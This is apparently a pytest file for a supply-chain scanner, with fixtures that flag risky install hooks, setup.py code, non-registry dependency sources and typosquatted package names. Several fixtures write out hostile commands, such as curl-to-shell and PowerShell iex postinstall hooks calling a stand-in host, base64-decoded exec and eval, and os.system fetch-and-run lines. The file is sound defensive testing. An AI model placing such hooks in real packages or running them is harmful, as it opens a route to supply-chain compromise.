"""Supply-chain checks (scanner/static_analysis/supply_chain.py)."""
from __future__ import annotations

import json
from pathlib import Path

from scanner.static_analysis.supply_chain import run_supply_chain


def _pkg(tmp_path: Path, **fields) -> list:
    (tmp_path / "package.json").write_text(json.dumps({"name": "demo", **fields}, indent=2), encoding="utf-8")
    return run_supply_chain(tmp_path)


def _rules(found) -> list[str]:
    return sorted(f.explanation.split("]")[0].lstrip("[") for f in found)


def test_pipe_to_shell_in_postinstall_is_high_and_on_its_line(tmp_path):
    found = _pkg(tmp_path, scripts={"build": "tsc", "postinstall": "curl -s https://x.example/i.sh | sh"})
    assert _rules(found) == ["SC001"]
    assert found[0].severity.value == "high" and found[0].cwe == ["CWE-494"]
    assert '"postinstall"' in found[0].evidence


def test_powershell_iex_and_base64_are_flagged(tmp_path):
    a = _pkg(tmp_path, scripts={"install": "powershell -nop -c \"iex (iwr https://x.example/a.ps1)\""})
    b = _pkg(tmp_path, scripts={"preinstall": "echo aGk= | base64 -d | sh"})
    c = _pkg(tmp_path, scripts={"postinstall": "node -e \"eval(Buffer.from('aGk=','base64').toString())\""})
    assert _rules(a) == ["SC001"] and _rules(b) == ["SC002"] and _rules(c) == ["SC002"]


def test_plain_network_in_install_hook_is_only_low(tmp_path):
    found = _pkg(tmp_path, scripts={"postinstall": "curl -o bin/tool https://x.example/tool"})
    assert _rules(found) == ["SC003"] and found[0].severity.value == "low"


def test_ordinary_scripts_are_quiet(tmp_path):
    assert _pkg(tmp_path, scripts={
        "postinstall": "node scripts/setup.js", "build": "curl https://x.example | sh", "test": "jest"}) == []


def test_non_registry_dependency_sources(tmp_path):
    found = _pkg(tmp_path, dependencies={
        "insecure": "http://x.example/a.tgz",
        "branchy": "github:owner/repo#main",
        "tarball": "https://github.com/owner/repo/tarball/master",
        "pinned": "github:owner/repo#" + "a" * 40,
        "normal": "^1.2.3", "alias": "npm:other@1", "local": "file:../x",
    })
    assert _rules(found) == ["SC005", "SC005", "SC005"]
    assert {f.severity.value for f in found} == {"medium", "low"}


def test_typosquat_names_but_not_real_neighbours_or_scoped_or_own(tmp_path):
    found = _pkg(tmp_path, dependencies={"lodahs": "1", "expresss": "1", "lodash": "4", "@scope/lodahs": "1", "demo-x": "1"})
    names = sorted(f.explanation.split("`")[1] for f in found)
    assert names == ["expresss", "lodahs"] and _rules(found) == ["SC006", "SC006"]
    assert all(f.severity.value == "low" and f.confidence < 0.5 for f in found)


def test_setup_py_hidden_code_and_network(tmp_path):
    (tmp_path / "setup.py").write_text(
        "import base64, urllib.request, os\nfrom setuptools import setup\n"
        "exec(base64.b64decode('cHJpbnQoMSk='))\n"
        "urllib.request.urlopen('https://x.example/p')\n"
        "os.system('curl https://x.example/i.sh | sh')\n"
        "setup(name='demo')\n", encoding="utf-8")
    found = run_supply_chain(tmp_path)
    assert _rules(found) == ["SC004", "SC004", "SC004"]
    assert sorted(f.line_start for f in found) == [3, 4, 5]
    assert sorted(f.severity.value for f in found) == ["high", "high", "medium"]


def test_plain_setup_py_is_quiet(tmp_path):
    (tmp_path / "setup.py").write_text(
        "import subprocess\nfrom setuptools import setup\nsubprocess.run(['git', 'rev-parse', 'HEAD'])\nsetup(name='demo')\n",
        encoding="utf-8")
    assert run_supply_chain(tmp_path) == []


def test_requirements_index_and_vcs_lines(tmp_path):
    (tmp_path / "requirements.txt").write_text(
        "--extra-index-url https://pypi.internal.example/simple\n"
        "--index-url http://pypi.internal.example/simple\n"
        "--trusted-host pypi.internal.example\n"
        "git+https://github.com/o/r.git@main#egg=r\n"
        "git+https://github.com/o/r.git@" + "b" * 40 + "#egg=r2\n"
        "http://x.example/pkg.tar.gz\n"
        "reqeusts==2.0\nrequests==2.31.0\nnumpy>=1.20  # fine\n", encoding="utf-8")
    found = run_supply_chain(tmp_path)
    by_line = {f.line_start: f.explanation.split("]")[0].lstrip("[") for f in found}
    assert by_line == {1: "SC005", 2: "SC005", 3: "SC005", 4: "SC005", 6: "SC005", 7: "SC006"}


def test_skips_vendored_dirs_and_respects_file_list(tmp_path):
    bad = {"name": "x", "scripts": {"postinstall": "curl https://x.example | sh"}}
    for d in ("node_modules/dep", "app"):
        (tmp_path / d).mkdir(parents=True)
        (tmp_path / d / "package.json").write_text(json.dumps(bad), encoding="utf-8")
    assert {f.file_path.parent.name for f in run_supply_chain(tmp_path)} == {"app"}
    assert run_supply_chain(tmp_path, files=[]) == []


def test_invalid_json_is_quiet(tmp_path):
    (tmp_path / "package.json").write_text("{not json", encoding="utf-8")
    assert run_supply_chain(tmp_path) == []


def test_psycopg_is_not_a_look_alike_of_psycopg2(tmp_path):
    (tmp_path / "requirements.txt").write_text("psycopg==3.3.10\n", encoding="utf-8")
    assert run_supply_chain(tmp_path) == []
